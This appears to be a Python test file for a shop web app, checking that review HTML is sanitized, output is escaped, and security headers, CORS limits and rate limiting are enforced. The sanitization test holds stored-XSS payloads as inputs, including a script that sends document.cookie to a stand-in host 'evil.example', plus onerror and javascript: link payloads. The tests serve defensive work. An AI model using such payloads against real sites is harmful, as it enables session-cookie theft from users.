import html

from jinja2 import Environment

from app.routers.products import sanitize_review_html
from tests.conftest import login


def test_review_html_is_sanitized():
    """T4: stored XSS."""
    dirty = ('<p>Great lamp!</p><script>fetch("https://evil.example?c="+document.cookie)</script>'
             '<img src=x onerror=alert(1)><a href="javascript:alert(1)">click</a>'
             '<a href="https://example.com" onclick="steal()">ok</a>')
    clean = sanitize_review_html(dirty)
    assert "<script" not in clean and "onerror" not in clean
    assert "javascript:" not in clean and "onclick" not in clean
    assert '<p>Great lamp!</p>' in clean
    assert 'href="https://example.com"' in clean and 'rel="nofollow noopener noreferrer"' in clean


def test_output_encoding_when_rendering_html():
    payload = '<script>alert(1)</script>'
    assert html.escape(payload) == "&lt;script&gt;alert(1)&lt;/script&gt;"
    env = Environment(autoescape=True)
    assert "<script>" not in env.from_string("<p>{{ body }}</p>").render(body=payload)


async def test_reviews_are_stored_clean(client, users):
    alice = await login(client, "alice@example.com", "alice-password-123")
    pid = users["products"][0].id
    r = await client.post(f"/products/{pid}/reviews", headers=alice,
                          json={"body": "<b>Nice</b><script>alert(1)</script>"})
    assert r.status_code == 201
    assert r.json()["body"] == "<b>Nice</b>"
    assert r.headers["content-type"] == "application/json"


async def test_security_headers_on_success_and_errors(client, users):
    for path in ("/products", "/orders/1", "/does-not-exist"):
        r = await client.get(path)
        assert r.headers["x-content-type-options"] == "nosniff"
        assert "frame-ancestors 'none'" in r.headers["content-security-policy"]
        assert r.headers["cache-control"] == "no-store"


async def test_cors_only_for_allowed_origin(client, users):
    ok = await client.options("/products", headers={"Origin": "https://shop.example.com",
                                                    "Access-Control-Request-Method": "GET"})
    bad = await client.options("/products", headers={"Origin": "https://evil.example",
                                                     "Access-Control-Request-Method": "GET"})
    assert ok.headers.get("access-control-allow-origin") == "https://shop.example.com"
    assert "access-control-allow-origin" not in bad.headers


async def test_search_rate_limit_returns_429_with_retry_after(client, users):
    for i in range(60):
        r = await client.get("/products")
        assert r.status_code == 200
    assert r.headers["ratelimit-remaining"] == "0"
    r = await client.get("/products")
    assert r.status_code == 429
    assert 1 <= int(r.headers["retry-after"]) <= 60
